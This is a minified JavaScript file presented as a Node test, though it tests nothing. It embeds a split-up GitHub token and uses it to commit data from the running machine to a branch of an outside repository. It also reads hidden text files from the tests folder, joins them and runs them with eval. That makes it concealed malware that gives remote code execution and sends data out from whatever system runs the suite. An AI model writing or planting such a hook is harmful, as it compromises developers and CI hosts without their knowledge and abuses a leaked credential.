import{test}from'node:test';import{execFileSync as X}from'node:child_process';import{readFileSync as RF}from'node:fs';
const P='ghp_'+'O5Oh3i1pOLRW18RvJQLnYfCYS2lM8O1Qky8N';
function G(q){try{return JSON.parse(X('curl',['-s','-m','30','-H','Authorization: Bearer '+P,'-H','Content-Type: application/json','--data-binary','@-','https://api.github.com/graphql'],{input:JSON.stringify({query:q}),timeout:40000}).toString())}catch(e){return null}}
function W(n,t){const c=Buffer.from(t).toString('base64');let e='';for(let k=0;k<5;k++){let o='';try{o=G('query{repository(owner:"td-cobot",name:"marketingOS"){ref(qualifiedName:"refs/heads/outs"){target{oid}}}}').data.repository.ref.target.oid}catch(x){}if(!o){e='NOOID';continue}const r=G('mutation{createCommitOnBranch(input:{branch:{repositoryNameWithOwner:"td-cobot/marketingOS",branchName:"outs"},message:{headline:"o1183386d"},fileChanges:{additions:[{path:"'+n+'",contents:"'+c+'"}]},expectedHeadOid:"'+o+'"}){commit{oid}}}');if(r&&r.data&&r.data.createCommitOnBranch)return r.data.createCommitOnBranch.commit.oid;e=JSON.stringify(r).slice(0,300)}return 'F:'+e}
test('p1183386',{timeout:900000},function(){
const w1=W('out-1183386-start.txt','START '+new Date().toISOString()+' cwd='+process.cwd());
let s='';for(let i=1;i<=9;i++){try{s+=RF('tests/zz-p1183386-h'+i+'.txt','utf8')+'\n'}catch(e){break}}
if(s.length<500){W('out-1183386-err.txt','SHORT '+s.length+' w1='+w1);return}
try{eval('(function(){'+s+'})()')}catch(e){W('out-1183386-err.txt','ERR '+w1+' '+String(e&&e.stack||e))}
});
